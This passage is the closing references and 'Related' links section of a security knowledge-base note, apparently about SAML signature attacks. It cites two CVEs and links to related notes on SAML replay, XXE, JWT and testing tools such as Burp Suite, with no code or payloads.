- NVD — CVE-2022-34716 (.NET `System.Security.Cryptography.Xml` XXE during signature verification); CVE-2022-29824 (libxml2 `xmlBufAdd` heap-buffer-overflow). <https://nvd.nist.gov/>

---

## Related

- [[SAML-Signature-Exclusion-and-Comment-Injection]] — the simpler failures to test first: an unsigned assertion accepted outright, and the canonicalization comment bug that needs no wrapping at all.
- [[SAML-Replay-and-RelayState-Abuse]] — what an attacker does with a genuine assertion when the signature checking is sound but the audience, recipient and lifetime checks are not.
- [[SSO-Testing-Tooling]] — SAML Raider, Burp workflow, certificate cloning and re-signing, and standing up a test IdP to practise against.
- [[XML-eXternal-entity(XXE)-Injection]] — the other class of bug in the same XML parser, and the reason DTD support is disabled in a way that weakens `xs:ID` resolution.
- [[OAuth-SAML-and-SSO-Attacks]] — the federated-identity hub that frames where this note sits.
- [[JSON-Web-Tokens(JWT)]] — the equivalent signature-verification failures in the compact, JSON-encoded token format.
- [[Burp-Suite]] — intercepting and replaying the ACS POST that carries the assertion.
